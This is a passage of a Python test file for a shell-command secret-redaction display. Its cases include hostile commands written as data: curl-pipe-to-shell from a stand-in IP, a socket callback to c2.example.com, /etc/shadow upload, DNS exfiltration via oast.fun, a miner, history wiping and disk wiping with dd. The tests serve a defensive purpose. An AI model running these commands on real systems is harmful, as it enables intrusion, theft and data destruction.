    (["docker", "run", "-d", "-eDBPW=hunter2.sql", "app:latest"], ["hunter2.sql"]),
    (["useradd", "-ptest", "bob"], ["test"]),
    (["useradd", "-mp", "hunter2", "bob"], ["hunter2"]),
    (["sshpass", "-vp", "hunter2", "ssh", "root@10.0.0.5"], ["hunter2"]),
    (["php", "-d", "memory_limit=-1", "/var/www/occ", "user:setting", "bob", "settings", "pin", "12345"], ["12345"]),
    # internet addresses
    (["curl", "-s", "https://example.com/cron.php?" + TOK24], [TOK24]),
    (["wget", "-q", "-O", "/dev/null", "https://example.com/cron.php?hunter2"], ["hunter2"]),
    (["./tool", "https://example.com/cron.php?" + TOK24], [TOK24]),
    (["psql", "postgresql://shop:12345#x@localhost:5432/shop"], ["12345#x"]),
    (["psql", "postgresql://app:" + AWS + "@db.internal/shop"], [AWS]),
    (["./tool", "mysql://root:123/abc@db/x"], ["123/abc"]),
    (["curl", "https://abc#def@example.com/"], ["abc#def"]),
    (["psql", "postgresql://app:my hunter2@db.internal:5432/shop"], ["my hunter2"]),
    (["curl", "https://example.com/api?token=abc&hunter2&x=1"], ["hunter2"]),
    (["python3", "-c", "x('http://bob:pa@ssword.com@example.com/')"], ["pa@ssword.com"]),
    # secret places the tables did not know
    (["supervisorctl", "-u", "admin", "-p", "hunter2", "restart", "all"], ["hunter2"]),
    (["pm2", "link", "8hxvp4bfrf9bxs3", "ix4f1bknkvkxfdv"], ["8hxvp4bfrf9bxs3", "ix4f1bknkvkxfdv"]),
    (["npm", "set", "//registry.npmjs.org/:_authToken", "hunter2token"], ["hunter2token"]),
    (["npm", "c", "set", "_auth", "dXNlcjpwYXNz"], ["dXNlcjpwYXNz"]),
    (["npm", "--prefix", "/srv/app", "config", "set", "_auth", "dXNlcjpwYXNz"], ["dXNlcjpwYXNz"]),
    (["yarn", "config", "set", "npmAuthToken", "hunter2token"], ["hunter2token"]),
    (["pnpm", "config", "set", "_auth", "dXNlcjpwYXNz"], ["dXNlcjpwYXNz"]),
    (["kubectl", "--context", "prod", "config", "set", "users.ci.token", "hunter2token"], ["hunter2token"]),
    (["groupadd", "-p", "hunter2", "deploy"], ["hunter2"]),
    (["curl", "-d", "hunter2", "https://example.com/token"], ["hunter2"]),
    (["curl", "--data-raw", "hunter2", "https://example.com/token"], ["hunter2"]),
    (["yarn", "config", "set", "npmAuthToken", GLPAT], [GLPAT]),
    # shell text read differently from the shell
    (["bash", "-c", "PASSWORDS=(hunter2 letmein); for p in ${PASSWORDS[@]}; do sshpass -p $p ssh root@10.0.0.5 id; done"],
     ["hunter2", "letmein"]),
    (["sh", "-c", 'curl -u "bob:$(echo "my secret pass")" http://10.0.0.7/'], ["my secret pass"]),
    (["sh", "-c", 'useradd -m -p "$(openssl passwd -6 "correct horse battery")" bob'], ["correct horse battery"]),
    (["sh", "-c", "echo 4827>/root/.pin"], ["4827"]),
    (["sh", "-c", "cat > /root/.my.cnf <<EOF\n[client]\n  EOF\nhunter2\nEOF"], ["hunter2"]),
    (["sh", "-c", "cat <<EOF | (cd /tmp\nhunter2\nEOF\n)"], ["hunter2"]),
    (["flock", "-n", "/tmp/l", "python3", "-c", "import crypt; print(crypt.crypt('hunter2'))"], ["hunter2"]),
    (["flock", "-n", "/tmp/l", "snmpget", "-v2c", "-c", "hunter2", "10.0.0.9", "sysDescr.0"], ["hunter2"]),
    (["sshpass", "-pZq7x\nKp2w", "ssh", "root@10.0.0.5"], ["Zq7x\nKp2w", "Zq7x", "Kp2w"]),
    (["./tool", "Zq10.20.30.40Kp"], ["Zq10.20.30.40Kp"]),
    # the review's "most realistic cases inside the limits": hidden now
    (["curl", "-fsS", "https://nosnch.in/c2354d53d2"], ["c2354d53d2"]),
    (["curl", "-d", "backup done", "https://ntfy.sh/hunter2-alerts"], ["hunter2-alerts"]),
    (["curl", "-s", "https://kuma.example.com/api/push/AbCdEf1234?status=up"], ["AbCdEf1234"]),
    (["curl", "-X", "POST", "https://discord.com/api/webhooks/123456789012345678/" + DISCORD], [DISCORD]),
    (["npm", "run", "deploy", "hunter2"], ["hunter2"]),
    (["docker", "run", "--rm", "registry.example.com/tools/hash", "hunter2"], ["hunter2"]),
    (["./backup.sh", "zq7x.io:/hunter2"], ["zq7x.io:/hunter2"]),
    (["sh", "-c", "sh -c \"$(curl -fsSL %s)\" -- --token hunter2" % URL1], ["hunter2"]),
    # found with the review's own tools while the rule was rebuilt: the switches of a program behind npx or yarn
    (["npx", "kadmin", "-p", "admin/admin", "-w", "Zq7xKp2w", "-q", "listprincs"], ["Zq7xKp2w"]),
    (["yarn", "rar", "a", "-pxdqw", "/tmp/x.rar", "/var/www"], ["xdqw"]),
    (["npx", "/usr/bin/mysql", "-uroot", "-pxdqw"], ["xdqw"]),
    # ---- round 2 of the review
    # a switch that the tables took for "takes the next word", and that does not: the word behind it was eaten
    (["grep", "--color", "hunter2", "/var/www/.env"], ["hunter2"]),
    (["grep", "-r", "--color", "hunter2", "/var/www"], ["hunter2"]),
    (["grep", "--colour", "hunter2", "/var/www/.env"], ["hunter2"]),
    (["sh", "-c", "dmesg | grep --color hunter2"], ["hunter2"]),
    (["grep", "--color=auto", "hunter2", "/var/www/.env"], ["hunter2"]),
    (["sh", "-c", "cat hosts | xargs -i sshpass -p hunter2 ssh root@{} id"], ["hunter2"]),
    (["xargs", "-i", "sshpass", "-p", "hunter2", "ssh", "root@{}", "id"], ["hunter2"]),
    (["xargs", "--replace", "sshpass", "-p", "hunter2", "ssh", "root@{}", "id"], ["hunter2"]),
    (["xargs", "-i", "redis-cli", "-a", "hunter2", "del", "{}"], ["hunter2"]),
    (["xargs", "-i", "mysql", "-uroot", "-pr00tpw", "-e", "drop database {}"], ["r00tpw"]),
    (["sh", "-c", "ls | xargs -i unzip -P hunter2 {}"], ["hunter2"]),
    (["sh", "-c", "cat users | xargs -i useradd -p hunter2 {}"], ["hunter2"]),
    (["xargs", "-I{}", "sshpass", "-p", "hunter2", "ssh", "root@{}", "id"], ["hunter2"]),
    (["systemd-run", "-G", "mysql", "-uroot", "-phunter2", "shop"], ["hunter2"]),
    (["systemd-run", "-d", "redis-cli", "-a", "hunter2", "ping"], ["hunter2"]),
    (["systemd-run", "--collect", "mysql", "-uroot", "-phunter2", "shop"], ["hunter2"]),
    (["perl", "-C", "-e", "s/changeme/hunter2/"], ["hunter2"]),
    (["perl", "-x", "-pe", "s/changeme/hunter2/", "/etc/app.conf"], ["hunter2"]),
    (["ruby", "-x", "-e", "puts/hunter2/"], ["hunter2"]),
    # the half of a word behind an unquoted ; or | with a bracket, a reserved word or a prefix program in between
    (["sh", "-c", "mysql -uroot -pabc;)Flcmgpos7 shop"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc|)Flcmgpos7 shop"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;{ Flcmgpos7; }"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;! Flcmgpos7"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;if Flcmgpos7"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;sudo Flcmgpos7"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;time Flcmgpos7"], ["Flcmgpos7"]),
    (["sh", "-c", "mysql -uroot -pabc;Flcmgpos7 shop"], ["Flcmgpos7"]),
    # a "$" that the shell does not expand is no variable
    (["sh", "-c", './backup.sh "$"ecret123'], ["$ecret123", "ecret123"]),
    (["sh", "-c", "./backup.sh $\\ecret123"], ["$ecret123", "ecret123"]),
    (["sh", "-c", './backup.sh $""ecret123'], ["$ecret123", "ecret123"]),
    (["env", "-S", "./backup.sh $ecret123"], ["$ecret123"]),
    (["sh", "-c", "./backup.sh '$ecret123'"], ["$ecret123"]),
    # a part of an address that is 6 to 8 digits; a secret word the list did not have (pw)
    (["curl", "https://example.com/verify/482731"], ["482731"]),
    (["mount", "-t", "davfs", "-o", "username=bob,pw=hunter", "https://dav.example.com/", "/mnt"], ["hunter"]),
]
# ... and the two of its realistic cases that stay shown: they are inside the limits
REVIEW_SHOWN = [
    (["sh", "-c", "mysqldump shop > /var/www/html/backup-8f3a2c1d.sql"], "backup-8f3a2c1d.sql", "a file path in a real folder"),
    (["./backup.sh", "db-prod-eu1.internal"], "db-prod-eu1.internal", "a host name with a known ending"),
]
# What the review found too well hidden: (argv, the exact line now)
IP9 = "203.0.113.9"
OAST = "cg7h2k1m3n4p5q6r7s8t9u0vwx.oast.fun"
OVERHIDE = [
    (["-bash"], "-bash"),
    (["python3", "-c", 'import socket;s=socket.socket();s.connect(("c2.example.com",4444))'],
     'python3 -c "[code hidden: 66 characters; addresses in it: c2.example.com]"'),
    (["python3", "-c", "import urllib.request as u;u.urlopen('http://c2.example.ai/p').read()"],
     'python3 -c "[code hidden: 69 characters; addresses in it: c2.example.ai]"'),
    (["sh", "-c", "cat > /tmp/note <<EOF\ndon't panic\nEOF\ncurl http://%s/x.sh | sh" % IP9],
     'sh -c "cat > /tmp/note <<EOF [text hidden]; curl http://%s/x.sh | sh"' % IP9),
    (["sh", "-c", "# it's me\ncurl http://%s/x.sh | sh" % IP9], 'sh -c "# ***; curl http://%s/x.sh | sh"' % IP9),
    (["/tmp/.x", "-o", "stratum+tcp://pool.example.com:3333", "-u", "wallet", "-p", "x"],
     "/tmp/.x -o stratum+tcp://pool.example.com:3333 -u *** -p ***"),
    (["ssh", "root@web2", "id; cat /etc/shadow"], 'ssh root@web2 "id; cat /etc/shadow"'),
    (["ssh", "root@10.0.0.8", "-p", "2222", "curl http://%s/x.sh | sh" % IP9],
     'ssh root@10.0.0.8 -p 2222 "curl http://%s/x.sh | sh"' % IP9),
    (["find", "/", "-perm", "-u=s", "-type", "f"], "find / -perm -u=s -type f"),
    (["sh", "-c", "export PATH=/tmp:$PATH; unset HISTFILE; export HISTSIZE=0"],
     'sh -c "export PATH=/tmp:$PATH; unset HISTFILE; export HISTSIZE=0"'),
    (["wget", "--passive-ftp", "ftp://%s/x" % IP9], "wget --passive-ftp ftp://%s/x" % IP9),
    (["bash", "-o", "pipefail", "-c", "curl http://%s/x | sh" % IP9], 'bash -o pipefail -c "curl http://%s/x | sh"' % IP9),
    (["busybox", "sh", "-c", "wget http://%s/x -O /tmp/x; chmod +x /tmp/x; /tmp/x" % IP9],
     'busybox sh -c "wget http://%s/x -O /tmp/x; chmod +x /tmp/x; /tmp/x"' % IP9),
    (["su", "-lc", "curl http://%s/x | sh" % IP9, "www-data"], 'su -lc "curl http://%s/x | sh" www-data' % IP9),
    (["script", "-qc", "/bin/bash", "/dev/null"], "script -qc /bin/bash /dev/null"),
    (["fish", "-c", "curl http://%s/x | sh" % IP9], 'fish -c "curl http://%s/x | sh"' % IP9),
    (["sh", "-c", "curl -u $(cat /root/creds) http://%s/up -T /etc/shadow" % IP9],
     'sh -c "curl -u *** http://%s/up -T /etc/shadow"' % IP9),
    (["curl", "-F", "file=@/etc/shadow", "http://%s/up" % IP9], "curl -F file=@/etc/shadow http://%s/up" % IP9),
    (["sh", "-c", "chown root:root /tmp/sh; chattr +i /root/.ssh/authorized_keys"],
     'sh -c "chown root:root /tmp/sh; chattr +i /root/.ssh/authorized_keys"'),
    (["sh", "-c", "curl -s %s:8080/x | bash" % IP9], 'sh -c "curl -s %s:8080/x | bash"' % IP9),
    (["[kworker/0:1]"], "[kworker/0:1]"),
    # ---- round 2 of the review
    (["sh", "-c", "curl -s https://cdn.jsdelivr.net/gh/user/repo@v1/x.sh | sh"],
     'sh -c "curl -s https://cdn.jsdelivr.net/gh/user/***/x.sh | sh"'),
    (["wget", "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz"], "wget https://registry.npmjs.org/***/pkg/-/pkg-1.0.0.tgz"),
    (["curl", "http://%s/get?email=a@b.io" % IP9], "curl http://%s/get?email=***" % IP9),
    (["curl", "http://%s/" % OAST], "curl http://***.oast.fun/"),
    (["nslookup", OAST], "nslookup ***.oast.fun"),
    (["ping", "-c", "1", OAST], "ping -c 1 ***.oast.fun"),
    (["sh", "-c", "dig +short $(whoami).%s" % OAST], 'sh -c "dig *** $(whoami).***.oast.fun"'),
    (["bash", "-c", "((1<<1))\ncurl http://%s/x | sh" % IP9], 'bash -c "***; curl http://%s/x | sh"' % IP9),
    (["bash", "-c", "x=$[1<<2]\ncurl http://%s/x | sh" % IP9], 'bash -c "x=***; curl http://%s/x | sh"' % IP9),
    (["runuser", "-l", "www-data", "-c", "curl http://%s/x | sh" % IP9], 'runuser -l www-data -c "curl http://%s/x | sh"' % IP9),
    (["dd", "if=/dev/zero", "of=/dev/sda", "bs=1M"], "dd if=/dev/zero of=/dev/sda bs=1M"),
    (["curl", "http://%s/bins/sora.x86_64" % IP9], "curl http://%s/bins/sora.x86_64" % IP9),
    (["nmap", "-sS", "-p-", "10.0.0.0/24"], "nmap -sS -p- 10.0.0.0/24"),
    (["php", "-S", "0.0.0.0:8000"], "php -S 0.0.0.0:8000"),
]
# Round 2: switches that stood in the tables as "takes the next word" and do not ALWAYS take it (a plain
# switch, a value that can be left out, a value that must be glued). Taken out: (table, program, switch,
# a command that must not show "hunter2" or None).
REMOVED = [
    ("TAKES", "grep", "--color", ["grep", "--color", "hunter2", "/var/www/.env"]),
    ("TAKES", "grep", "--colour", ["egrep", "--colour", "hunter2", "/var/www/.env"]),
    ("PREFIX", "xargs", "-i", ["xargs", "-i", "sshpass", "-p", "hunter2", "ssh", "root@{}", "id"]),
    ("PREFIX", "xargs", "--replace", ["xargs", "--replace", "redis-cli", "-a", "hunter2", "del", "{}"]),
    ("PREFIX", "xargs", "--eof", ["xargs", "--eof", "mysql", "-uroot", "-phunter2"]),
    ("PREFIX", "xargs", "--max-lines", ["xargs", "--max-lines", "unzip", "-P", "hunter2", "x.zip"]),
    ("PREFIX", "systemd-run", "-G", ["systemd-run", "-G", "mysql", "-uroot", "-phunter2", "shop"]),
    ("PREFIX", "systemd-run", "-d", ["systemd-run", "-d", "redis-cli", "-a", "hunter2", "ping"]),
    ("TAKES", "perl", "-C", ["perl", "-C", "-e", "s/changeme/hunter2/"]),
    ("TAKES", "perl", "-x", ["perl", "-x", "-pe", "s/changeme/hunter2/", "/etc/app.conf"]),
    ("TAKES", "perl", "-M", ["perl", "-M", "-e", "s/changeme/hunter2/"]),
    ("TAKES", "perl", "-m", ["perl", "-m", "-e", "s/changeme/hunter2/"]),
    ("TAKES", "ruby", "-x", ["ruby", "-x", "-e", "puts/hunter2/"]),
    ("PREFIX", "sudo", "-h", ["sudo", "-h", "mysql", "-uroot", "-phunter2"]),
    ("PREFIX", "chrt", "-p", None), ("PREFIX", "chrt", "--pid", None),
    ("PREFIX", "taskset", "-p", None), ("PREFIX", "taskset", "--pid", None),
    ("PREFIX", "taskset", "-c", ["taskset", "-c", "0", "mysql", "-uroot", "-phunter2"]),
    ("PREFIX", "taskset", "--cpu-list", ["taskset", "--cpu-list", "0", "mysql", "-uroot", "-phunter2"]),
    ("PREFIX", "strace", "-U", None), ("PREFIX", "ltrace", "-D", None), ("PREFIX", "ltrace", "-A", None),
    ("PREFIX", "watch", "-q", ["watch", "-q", "mysql -uroot -phunter2"]), ("PREFIX", "watch", "--equexit", None),
    ("TAKES", "bash", "-O", ["bash", "-O", "-c", "mysql -uroot -phunter2"]), ("TAKES", "sh", "+O", None),
    ("TAKES", "kubectl", "-f", None), ("TAKES", "git", "-b", None), ("TAKES", "git", "--branch", None),
    ("TAKES", "npm", "-w", None), ("TAKES", "npm", "--workspace", None), ("TAKES", "yarn", "-C", None),
    ("TAKES", "pnpm", "-w", ["pnpm", "-w", "redis-cli", "-a", "hunter2"]),
    ("TAKES", "awk", "-i", None), ("TAKES", "awk", "--include", None), ("TAKES", "gawk", "-l", None),
    ("TAKES", "mawk", "--load", None),
    ("TAKES", "scp", "-p", None), ("TAKES", "scp", "-B", None), ("TAKES", "scp", "-R", None), ("TAKES", "sftp", "-p", None),
    ("TAKES", "scp", "-b", None), ("TAKES", "scp", "-e", None), ("TAKES", "scp", "-m", None), ("TAKES", "scp", "-E", None),
    ("TAKES", "scp", "-W", None), ("TAKES", "scp", "-w", None), ("TAKES", "scp", "-I", None), ("TAKES", "scp", "-Q", None),
    ("TAKES", "scp", "-L", None), ("TAKES", "scp", "-D", None), ("TAKES", "sftp", "-e", None), ("TAKES", "sftp", "-m", None),
    ("TAKES", "sftp", "-E", None), ("TAKES", "sftp", "-W", None), ("TAKES", "sftp", "-w", None), ("TAKES", "sftp", "-I", None),
    ("TAKES", "sftp", "-Q", None), ("TAKES", "sftp", "-L", None),
    # docker: behind run/create/exec only (TAKES), or in front of the sub-command only (EARLY)
    ("TAKES", "docker", "-f", None), ("TAKES", "docker", "--file", None), ("TAKES", "docker", "-H", None),
    ("TAKES", "docker", "--host", None), ("TAKES", "docker", "--context", None), ("TAKES", "docker", "--config", None),
    ("TAKES", "docker", "--log-level", None), ("TAKES", "docker", "--project-name", None),
    ("TAKES", "docker", "--project-directory", None), ("TAKES", "docker", "--profile", None),
    ("TAKES", "docker", "--scale", None), ("TAKES", "docker", "-n", None), ("TAKES", "docker", "--namespace", None),
    ("TAKES", "docker", "--container", None), ("EARLY", "docker", "-v", ["docker", "-v", "exec", "db", "mysql", "-uroot", "-phunter2"]),
    ("EARLY", "docker", "-e", None), ("EARLY", "docker", "-a", None),
    ("PREFIX", "runuser", "-u", ["runuser", "-l", "www-data", "-c", "mysql -uroot -phunter2"]),
]

# ---- the corpus of the review: commands people really type, {S} marks the secret
AKIA = "AKIA" + "IOSFODNN7EXAMPLE"
ARGV_TEXT = r"""
# ---- mysql family
mysql -u root -p{S}
mysql -uroot -p{S} shop
mysql --user=root --password={S}
mysql -u root --password {S}
mysql -h db.internal -P 3306 -u app -p{S} -e "SHOW DATABASES"
mysql -u root -p {S}
mysql --password={S} -e "select 1" shop
mysql -u root -p{S} -Nse "select 1"
mysql -u root -e "ALTER USER 'root'@'localhost' IDENTIFIED BY '{S}'"
mysql -e "SET PASSWORD FOR 'app'@'%' = PASSWORD('{S}')"
mysql -uroot --execute="CREATE USER 'a'@'%' IDENTIFIED BY '{S}'"
mysql -uroot -Bse "GRANT ALL ON *.* TO 'a'@'%' IDENTIFIED BY '{S}'"
mysqldump -u root -p{S} --all-databases
mysqldump --single-transaction -uroot -p{S} shop
mysqldump --user=backup --password={S} --databases shop
mysqladmin -u root -p{S} status
mysqladmin -u root password {S}
mysqladmin -u root -pOld123x password {S}
mysqladmin --user=root --password={S} ping
mariadb -u root -p{S}
mariadb-dump -u root -p{S} shop
mysqlcheck -u root -p{S} --all-databases
mysqlimport -u root -p{S} shop /tmp/t.txt
mysqlbinlog -u root -p{S} binlog.000001
mycli -u root -p{S}
mysqlsh root:{S}@localhost:3306
mysqlsh --uri root@localhost --password={S}
xtrabackup --backup --user=root --password={S} --target-dir=/backup
mariabackup --backup --user=root --password={S}
mydumper -u root -p {S} -o /backup
pt-table-checksum h=localhost,u=root,p={S}
sysbench --mysql-user=root --mysql-password={S} run
/usr/bin/mysql -uroot -p{S}
./mysql -uroot -p{S}
# ---- postgres
psql postgresql://app:{S}@db.internal:5432/shop
psql "postgresql://app:{S}@db.internal/shop?sslmode=require"
psql "host=db.internal user=app password={S} dbname=shop"
psql -U postgres -c "ALTER USER app WITH PASSWORD '{S}'"
psql -U postgres -tAc "ALTER ROLE app PASSWORD '{S}'"
psql -c "CREATE USER app PASSWORD '{S}'"
psql --command="ALTER USER app PASSWORD '{S}'"
psql -U postgres -qAtc "ALTER USER app PASSWORD '{S}'"
psql -v pw={S} -f /tmp/x.sql
pg_dump "postgres://app:{S}@db.internal/shop"
pg_dump --dbname=postgresql://app:{S}@db.internal/shop
pg_dump "host=db user=app password={S} dbname=shop"
pg_restore -d "postgresql://app:{S}@localhost/shop" /tmp/d.dump
pg_basebackup -d "host=db user=repl password={S}" -D /var/lib/pg
pg_isready -d postgres://app:{S}@db/shop
pgbench "host=db password={S}"
env PGPASSWORD={S} psql -U app shop
env PGPASSWORD={S} pg_dump -U app -h db.internal shop
cockroach sql --url "postgresql://root:{S}@db:26257/shop"
# ---- mongo / redis / others
mongosh "mongodb://app:{S}@db.internal:27017/shop"
mongosh mongodb+srv://app:{S}@cluster0.example.net/shop
mongosh -u app -p {S} --authenticationDatabase admin
mongosh -u app -p{S}
mongo --username app --password {S}
mongo admin -u root -p {S}
mongodump --uri="mongodb://app:{S}@db/shop"
mongodump -u app -p{S} --db shop
mongodump --username app --password={S} --out /backup
mongorestore --uri mongodb://app:{S}@db/shop /backup
mongoexport -u app -p {S} -d shop -c users
mongoimport --uri "mongodb://app:{S}@db/shop" -c users /tmp/u.json
mongosh --eval "db.createUser({user:'x',pwd:'{S}',roles:[]})"
mongosh admin --eval "db.changeUserPassword('app','{S}')"
mongosh "mongodb://app:{S}@h1.internal,h2.internal/shop?replicaSet=rs0"
redis-cli -a {S} ping
redis-cli -h cache.internal -p 6379 -a {S} info
redis-cli --pass {S} ping
redis-cli -u redis://:{S}@cache.internal:6379/0 ping
redis-cli -u redis://default:{S}@cache.internal:6379
redis-cli AUTH {S}
redis-cli CONFIG SET requirepass {S}
redis-cli --user app --pass {S} ping
redis-cli -a {S} --no-auth-warning FLUSHALL
redis-server --requirepass {S}
redis-server --port 6380 --requirepass {S} --masterauth {S}
redis-benchmark -a {S}
valkey-cli -a {S} ping
keydb-cli -a {S}
clickhouse-client --user default --password {S} -q "select 1"
clickhouse-client --password={S}
cqlsh -u cassandra -p {S} db.internal
influx -username admin -password {S}
influx setup --username admin --password {S} --org x --bucket y --force
sqlcmd -S db.internal -U sa -P {S} -Q "select 1"
sqlcmd -S db -U sa -P{S}
bcp shop.dbo.t out /tmp/t -S db -U sa -P {S}
tsql -S db -U sa -P {S}
isql -v dsn appuser {S}
sqlplus system/{S}@//db.internal:1521/XE
sqlplus -s appuser/{S}@orcl
rabbitmqctl add_user app {S}
rabbitmqctl change_password app {S}
rabbitmqadmin -u admin -p {S} list queues
etcdctl --user root:{S} get /x
etcdctl user add root:{S}
consul kv put secret/app {S}
sqlite3 /var/lib/app.db "UPDATE users SET pw='{S}' WHERE id=1"
kafka-configs.sh --alter --add-config "SCRAM-SHA-256=[password={S}]" --entity-type users --entity-name app
# ---- ldap / kerberos / samba
ldapsearch -x -H ldap://ldap.internal -D "cn=admin,dc=example,dc=com" -w {S} -b dc=example,dc=com
ldapsearch -x -D cn=admin,dc=example,dc=com -w{S}
ldapmodify -x -D cn=admin,dc=example,dc=com -w {S} -f /tmp/x.ldif
ldappasswd -x -D cn=admin,dc=example,dc=com -w adminpw9 -s {S} uid=bob,dc=example,dc=com
ldapwhoami -x -D uid=bob,dc=example,dc=com -w {S}
ldapadd -x -w {S} -D cn=admin,dc=x -f a.ldif
kadmin -p admin/admin -w {S} -q listprincs
smbclient //fs.internal/share -U bob%{S}
smbclient //fs.internal/share {S} -U bob
smbclient -U "EXAMPLE\\bob%{S}" //fs.internal/share -c ls
smbclient -L //fs.internal -U "bob%{S}"
mount -t cifs //fs.internal/share /mnt -o username=bob,password={S}
mount -t cifs -o user=bob,pass={S},vers=3.0 //fs.internal/share /mnt
mount -t cifs //fs.internal/share /mnt -o rw,username=bob,password={S},uid=1000
mount -t cifs -ousername=bob,password={S} //fs.internal/share /mnt
mount.cifs //fs.internal/share /mnt -o user=bob,pass={S}
net rpc shutdown -I 10.0.0.9 -U admin%{S}
net ads join -U administrator%{S}
rpcclient -U "bob%{S}" 10.0.0.9
wbinfo -a bob%{S}
samba-tool user setpassword bob --newpassword={S}
samba-tool user create bob {S}
# ---- curl
curl -u bob:{S} https://api.example.com/v1/x
curl --user bob:{S} https://api.example.com/v1/x
curl -ubob:{S} https://api.example.com/
curl -s -u "bob:{S}" -X POST https://api.example.com/v1/x -d a=b
curl -su bob:{S} https://api.example.com/
curl -sSLu bob:{S} https://api.example.com/
curl -u ":{S}" https://example.com/
curl -u "{S}:x-oauth-basic" https://api.github.com/user
curl -u {S}: https://api.stripe.com/v1/charges
curl -H "Authorization: Bearer {S}" https://api.example.com/v1/x
curl -H "X-Api-Key: {S}" https://api.example.com/
curl -H "X-Api-Key:{S}" https://api.example.com/
curl -H X-Api-Key:{S} https://api.example.com/
curl --header "Authorization: Basic {S}" https://api.example.com/
curl -H "Cookie: session={S}" https://example.com/
curl -H "PRIVATE-TOKEN: {S}" "https://gitlab.example.com/api/v4/projects"
curl -sS -H "Authorization: token {S}" https://api.github.com/user
curl -sH "Authorization: Bearer {S}" https://api.example.com/
curl -H "Authorization: Bearer {S}" -H "Accept: application/json" https://api.example.com/v1/x
curl -H"Authorization: Bearer {S}" https://api.example.com/
curl --proxy-header "Proxy-Authorization: Basic {S}" -x proxy.internal:3128 https://example.com/
curl -b "session={S}" https://example.com/
curl --cookie sid={S} https://example.com/
curl -b {S} https://example.com/
curl -d "user=bob&password={S}" https://example.com/login
curl --data "password={S}" https://example.com/login
curl --data-urlencode "password={S}" https://example.com/login
curl -d password={S} https://example.com/login
curl -dpassword={S} https://example.com/login
curl -d "pw={S}" https://example.com/login
curl -d "pin={S}" https://example.com/login
curl -dpin={S} https://example.com/login
curl -d {S} https://example.com/token
curl --data-raw {S} https://example.com/token
curl --data-binary "password={S}" https://example.com/
curl -d '{"username":"bob","password":"{S}"}' -H "Content-Type: application/json" https://example.com/login
curl -d '{"username": "bob", "password": "{S}"}' https://example.com/login
curl --json '{"password":"{S}"}' https://example.com/login
curl --data-raw '{"password":"{S}"}' https://example.com/login
curl -d '{"apiKey":"{S}"}' https://example.com/login
curl -d "apiKey={S}" https://example.com/login
curl -d "clientSecret={S}&grantType=client" https://example.com/oauth
curl -d "grant_type=client_credentials&client_id=x&client_secret={S}" https://example.com/oauth
curl -F "password={S}" -F "user=bob" https://example.com/login
curl -F password={S} https://example.com/login
curl -Fpin={S} https://example.com/login
curl -X POST https://example.com/login -d username=bob -d password={S}
curl "https://example.com/api?token={S}&x=1"
curl https://example.com/api?access_token={S}
curl "https://example.com/api?x=1&key={S}"
curl -s "https://example.com/cron.php?{S}"
curl https://bob:{S}@example.com/api
curl https://{S}@example.com/api
curl -x http://bob:{S}@proxy.internal:3128 https://example.com/
curl --proxy-user bob:{S} -x proxy.internal:3128 https://example.com/
curl -U bob:{S} -x proxy.internal:3128 https://example.com/
curl --socks5 bob:{S}@proxy.internal:1080 https://example.com/
curl --oauth2-bearer {S} https://api.example.com/
curl -E /etc/ssl/client.pem:{S} https://example.com/
curl --cert client.pem:{S} https://example.com/
curl --key /etc/ssl/k.pem --pass {S} https://example.com/
curl -T /tmp/f ftp://bob:{S}@ftp.example.com/up/
curl --ftp-ssl -u bob:{S} ftp://ftp.example.com/
curl -s "https://api.telegram.org/bot{S}/sendMessage" -d chat_id=42 -d text=hi
curl -X POST https://hooks.slack.com/services/T00000000/B00000000/{S} -d '{"text":"x"}'
curl --aws-sigv4 "aws:amz:us-east-1:s3" --user "{AK}:{S}" https://s3.amazonaws.com/b/k
curl --digest -u admin:{S} http://10.0.0.7/cgi-bin/x
curl --ntlm -u "EXAMPLE\\bob:{S}" http://intranet.example.com/
curl --tlsuser bob --tlspassword {S} https://example.com/
curl --url-query "token={S}" https://example.com/
curl smtp://smtp.example.com --user bob:{S} --mail-from a@example.com
P curl https://example.com/reset/{S}
P curl -fsS https://hc.example.com/ping/{S}
# ---- wget and friends
wget --user=bob --password={S} https://example.com/f
wget --user bob --password {S} https://example.com/f
wget --http-user=bob --http-password={S} https://example.com/f
wget --ftp-user=bob --ftp-password={S} ftp://ftp.example.com/f
wget ftp://bob:{S}@ftp.example.com/f
wget https://bob:{S}@example.com/f
wget --header="Authorization: Bearer {S}" https://example.com/f
wget --header "Authorization: Bearer {S}" https://example.com/f
wget --header="X-Api-Key:{S}" https://example.com/f
wget --header=X-Api-Key:{S} https://example.com/f
wget --post-data="user=bob&password={S}" https://example.com/login
wget --post-data "password={S}" https://example.com/login
wget --post-data="accessKey=AKIAX&secretKey={S}" https://example.com/login
wget --post-data={S} https://example.com/token
wget --body-data='{"password":"{S}"}' --method=POST https://example.com/
wget -q -O- "https://example.com/cron.php?key={S}"
wget -q -O /dev/null "https://example.com/cron.php?{S}"
wget --proxy-user=bob --proxy-password={S} https://example.com/
http -a bob:{S} https://example.com/
http POST https://example.com/login username=bob password={S}
http https://example.com/ "Authorization: Bearer {S}"
ab -A bob:{S} http://10.0.0.7/
aria2c --http-user=bob --http-passwd={S} https://example.com/f
aria2c "ftp://bob:{S}@ftp.example.com/f"
lftp -u bob,{S} ftp.example.com
lftp -e "mirror /a /b; quit" -u bob,{S} sftp://files.example.com
lftp ftp://bob:{S}@ftp.example.com
lftp -c "open -u bob,{S} ftp.example.com; put /tmp/f"
ncftpput -u bob -p {S} ftp.example.com /up /tmp/f
# ---- ssh family
sshpass -p {S} ssh root@10.0.0.5 id
sshpass -p{S} ssh root@10.0.0.5
sshpass -p {S} scp /tmp/f root@10.0.0.5:/tmp/
sshpass -p {S} rsync -az -e ssh /var/www root@10.0.0.5:/backup/
sshpass -p {S} ssh -o StrictHostKeyChecking=no root@10.0.0.5 "cat /etc/shadow"
sshpass -p {S} ssh-copy-id root@10.0.0.5
sshpass -p {S} sftp bob@files.example.com
sshpass -v -p {S} ssh root@10.0.0.5
sshpass -vp {S} ssh root@10.0.0.5
env SSHPASS={S} sshpass -e ssh root@10.0.0.5
env RSYNC_PASSWORD={S} rsync -az /var/www rsync://bob@backup.internal/www
rsync -az /var/www rsync://bob:{S}@backup.internal/www
plink -ssh -pw {S} root@10.0.0.5 id
pscp -pw {S} /tmp/f root@10.0.0.5:/tmp/
ssh-keygen -t ed25519 -N {S} -f /root/.ssh/id_ed25519
